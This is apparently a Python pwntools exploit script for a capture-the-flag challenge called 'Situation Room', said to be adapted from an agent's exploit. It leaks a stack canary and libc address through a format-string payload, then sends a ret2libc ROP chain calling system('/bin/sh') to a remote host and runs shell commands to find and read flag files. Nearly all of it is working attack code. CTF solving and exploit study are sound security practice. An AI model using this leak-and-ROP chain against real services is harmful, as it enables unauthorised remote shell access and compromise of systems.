#!/usr/bin/env python3
"""Situation Room: format-string leak (canary + libc) then ret2libc. Adapted from the agent's exploit."""
import re
import time

from pwn import context, ELF, ROP, remote, p64

context.log_level = "error"
context.arch = "amd64"

HOST, PORT = "bore.pub", 40021
LIBC = "/tmp/libc.so.6"

l = ELF(LIBC, checksec=False)
SYSTEM = l.symbols["system"]
BINSH = next(l.search(b"/bin/sh\x00"))
POPRDI = ROP(l).find_gadget(["pop rdi", "ret"]).address
RET = ROP(l).find_gadget(["ret"]).address
START_CALL_MAIN = 0x2a1ca
print(f"system={SYSTEM:#x} binsh={BINSH:#x} poprdi={POPRDI:#x} ret={RET:#x}")

p = remote(HOST, PORT)
p.recvuntil(b"Officer ID: ")
p.send(b"|%23$p|%25$p|" + b"\x00")
p.recvuntil(b"Access log entry for: ")
line = p.recvuntil(b"Authority:")
print("LEAK:", line[:120])
parts = line.split(b"|")
canary = int(parts[1], 16)
retaddr = int(parts[2], 16)
print(f"canary={canary:#x} ret={retaddr:#x} low12={retaddr & 0xfff:#x}")
if (retaddr & 0xfff) != (START_CALL_MAIN & 0xfff):
    print("!! ret offset mismatch, aborting")
    raise SystemExit(1)
libc = retaddr - START_CALL_MAIN
print(f"libc base = {libc:#x}")

p.recvuntil(b"Transmit orders: ")
payload = b"A" * 0x48 + p64(canary) + p64(0)
payload += p64(libc + RET)
payload += p64(libc + POPRDI) + p64(libc + BINSH)
payload += p64(libc + SYSTEM)
p.send(payload)

try:
    p.recvuntil(b"logged", timeout=4)
except Exception:
    pass
time.sleep(0.3)
p.sendline(b"echo SHELL_OK; id; ls -la / /home 2>/dev/null")
time.sleep(1.2)
out = p.recv(timeout=5)
print("=== shell ===")
print(out.decode("utf-8", "replace"))

p.sendline(b"cat /flag* flag* /home/*/flag* /app/flag* 2>/dev/null")
time.sleep(1.2)
out2 = p.recv(timeout=5)
print("=== flag hunt ===")
print(out2.decode("utf-8", "replace"))

m = re.search(rb"zensectf\{[^}]*\}", out + out2)
if m:
    print("FLAG:", m.group(0).decode())
else:
    print("no flag captured")
